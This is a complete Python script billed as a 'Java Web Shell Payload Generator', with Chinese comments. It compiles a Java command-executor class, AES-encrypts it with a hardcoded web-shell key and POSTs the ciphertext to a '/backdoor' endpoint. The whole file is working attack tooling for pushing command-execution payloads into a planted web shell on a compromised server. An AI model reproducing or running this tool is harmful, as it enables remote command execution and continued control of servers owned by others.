#!/usr/bin/env python3
"""
Java Web Shell Payload Generator
"""

import base64
import subprocess
import os
import sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import requests

class PayloadGenerator:
    def __init__(self, key="e45e329feb5d925b"):
        self.key = key
        self.temp_dir = "temp_build"
        
    def create_temp_dir(self):
        """创建临时编译目录"""
        if not os.path.exists(self.temp_dir):
            os.makedirs(self.temp_dir)
    
    def cleanup(self):
        """清理临时文件"""
        if os.path.exists(self.temp_dir):
            for file in os.listdir(self.temp_dir):
                os.remove(os.path.join(self.temp_dir, file))
            os.rmdir(self.temp_dir)
    
    def compile_java_file(self, java_file_path):
        """
        编译Java文件为class文件
        """
        if not os.path.exists(java_file_path):
            raise FileNotFoundError(f"Java文件不存在: {java_file_path}")
        
        self.create_temp_dir()
        
        # 获取文件名和类名
        file_name = os.path.basename(java_file_path)
        class_name = file_name.replace('.java', '')
        
        # 复制Java文件到临时目录
        temp_java_path = os.path.join(self.temp_dir, file_name)
        with open(java_file_path, 'r', encoding='utf-8') as src:
            with open(temp_java_path, 'w', encoding='utf-8') as dst:
                dst.write(src.read())
        
        # 编译Java文件
        try:
            compile_cmd = ['javac', temp_java_path]
            result = subprocess.run(compile_cmd, capture_output=True, text=True, cwd=self.temp_dir)
            
            if result.returncode != 0:
                raise Exception(f"编译失败: {result.stderr}")
            
            # 读取编译后的class文件
            class_file_path = os.path.join(self.temp_dir, f"{class_name}.class")
            with open(class_file_path, 'rb') as f:
                class_bytes = f.read()
            
            return class_bytes
            
        except Exception as e:
            raise Exception(f"编译过程中出错: {str(e)}")
    
    def encrypt_payload(self, payload_bytes):
        """
        使用AES ECB模式加密payload
        """
        cipher = AES.new(self.key.encode('utf-8'), AES.MODE_ECB)
        padded_data = pad(payload_bytes, AES.block_size)
        encrypted_data = cipher.encrypt(padded_data)
        return base64.b64encode(encrypted_data).decode('utf-8')
    
    def generate_from_java(self, java_file_path, output_file=None):
        """
        从Java文件生成加密payload
        
        Args:
            java_file_path: Java源文件路径
            output_file: 输出文件路径（可选）
        
        Returns:
            base64编码的加密payload
        """
        try:
            print(f"[+] 编译Java文件: {java_file_path}")
            class_bytes = self.compile_java_file(java_file_path)
            print(f"[+] 编译成功，类文件大小: {len(class_bytes)} 字节")
            
            print(f"[+] 使用密钥加密: {self.key}")
            encrypted_payload = self.encrypt_payload(class_bytes)
            print(f"[+] 加密成功，payload长度: {len(encrypted_payload)} 字符")
            
            # 保存到文件
            if output_file:
                with open(output_file, 'w', encoding='utf-8') as f:
                    f.write(encrypted_payload)
                print(f"[+] Payload已保存到: {output_file}")
            
            return encrypted_payload
            
        except Exception as e:
            print(f"[-] 错误: {str(e)}")
            return None
        finally:
            self.cleanup()
    
    def send_payload(self, target_url, encrypted_payload):
        """
        发送payload到目标URL
        """
        try:
            headers = {
                'Content-Type': 'text/plain'
            }
            
            print(f"[+] 发送payload到: {target_url}")
            response = requests.post(target_url, data=encrypted_payload, headers=headers, timeout=30)
            
            print(f"[+] 响应状态码: {response.status_code}")
            print(f"[+] 响应内容长度: {len(response.text)}")
            
            return response
            
        except Exception as e:
            print(f"[-] 发送失败: {str(e)}")
            return None

def main():
    java_file = "CmdExecutor.java"
    target_url = "127.0.0.1:18964/backdoor"
    output_file = "payload.txt"

    key = "e45e329feb5d925b"

    generator = PayloadGenerator(key)

    # 生成payload
    payload = generator.generate_from_java(java_file, output_file)
    
    if payload and target_url:
        # 发送payload
        generator.send_payload(target_url, payload)

if __name__ == "__main__":
    main()